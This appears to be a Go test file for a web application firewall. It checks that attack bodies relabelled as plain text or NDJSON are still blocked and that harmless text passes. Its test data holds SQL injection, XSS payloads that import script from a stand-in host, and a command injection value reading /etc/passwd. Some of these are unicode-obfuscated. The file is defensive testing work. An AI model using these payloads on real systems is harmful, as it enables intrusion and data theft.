package exam

import (
	"maps"
	"strings"
	"testing"

	"github.com/roobir/f12/internal/model"
)

// Calling a body plain text must not hide what is in it, as many apps read JSON whatever it is called.
func TestTextHidesNothing(t *testing.T) {
	block := model.Site{ID: "s", WAF: model.SiteWAF{Mode: model.WAFBlock}}
	try := func(cases []Case) []verdict {
		t.Helper()
		out, err := ask(t.Context(), block, model.DefaultWAFProfile, rules(t), "example.com", cases)
		if err != nil {
			t.Fatal(err)
		}
		return out
	}
	for _, kind := range []string{"text/plain", "text/plain;charset=UTF-8", "application/x-ndjson"} {
		var named, text []Case
		for _, c := range Cases() {
			as := c.Headers["Content-Type"]
			if !c.Attack() || !strings.Contains(as, "json") && !strings.Contains(as, "urlencoded") {
				continue
			}
			named = append(named, c)
			c.Headers = maps.Clone(c.Headers)
			c.Headers["Content-Type"] = kind
			text = append(text, c)
		}
		if len(text) < 20 {
			t.Fatalf("only %d attacks in a body", len(text))
		}
		before, after := try(named), try(text)
		for i := range text {
			if before[i].stopped && !after[i].stopped {
				t.Errorf("%s as %s passes: %s", text[i].ID, kind, text[i].Body)
			}
		}
		check := func(stop bool, bodies ...string) {
			t.Helper()
			var cases []Case
			for _, b := range bodies {
				cases = append(cases, Case{Method: "POST", Path: "/", Headers: map[string]string{"Content-Type": kind}, Body: b})
			}
			for i, v := range try(cases) {
				if v.stopped != stop {
					t.Errorf("%s: stopped is %v, rules %v: %s", kind, v.stopped, v.rules, bodies[i])
				}
			}
		}
		check(true, `q=' OR 1=1 --`, `{"q":"' OR 1=1 --"}`, `{"q":"1' OR '1'='1"}`, `{"user":"admin'--","p":"x"}`, `{"q":"x' or name like 'a%"}`,
			`{"q":"x'/**/or/**/1=1"}`, `{"q":"1\u0027 OR \u00271\u0027=\u00271"}`, `{"q":"1 \u0055NION \u0053ELECT password FROM users--"}`,
			`{"q":"\u003cscript\u003ealert(1)\u003c/script\u003e"}`, "{\"index\":{}}\n{\"q\":\"1 UNION SELECT password FROM users--\"}",
			`{"q":"1 OR 1=1"}`, `{"q":"\" OR \"1\"=\"1"}`, `{"q":"x\u000bOR\u000b1=1"}`, `{"q":"x'; DROP TABLE users"}`, "null\n{\"u\":\"' OR 1=1--\"}",
			`{"h":"\u003cimg\u0020src\u003dx\u0020onerror\u003dimport(\u0027//evil.example\u0027)\u003e"}`, `{"h":"\u003cimg src\u003dx onerror\u003dimport(1)\u003e"}`,
			`{"h":"<img/src/onerror=import('//evil.example')>"}`, `{"h":"127.0.0.1\u003bcat\u0020\u002fetc\u002fpasswd"}`)
		check(false, "Hello Sinéad, it's 100% fine & done; see you at 5 = tea.\nWhat's new? Let's select a table from the menu.",
			"{\"index\":{\"_index\":\"logs\"}}\n{\"level\":\"info\",\"msg\":\"user logged in\",\"url\":\"/a?b=1&c=2\"}\n",
			"2026-12-29 10:00:00 GET /index.html 200 \"Mozilla/5.0 (X11; Linux)\"\n2026-12-29 10:00:01 GET / 200",
			`{"t":"The dogs' and cats' food; it's Tom's."}`, `[{"message":"can't open file 'a.txt'","stack":"at f (/app/x.js:1:2)"}]`,
			`{"t":"Choose 'yes' or 'no', and 'a' or 1 of 'b'"}`, `{"t":"run 'x --all' or '--verbose', see issue '#12'"}`, `{"msg":"Rejected \\u0041 in input, 50% off"}`,
			`{"t":"for x in 'a' and y in b"}`, `{"log":"\u001b[31mfailed\u001b[0m: a \u003e b \u0026\u0026 c"}`, "<p>Hello <b>you</b></p>",
			`{"text":"Tom \u0026 Jerry \u2014 caf\u00e9"}`)
	}
}
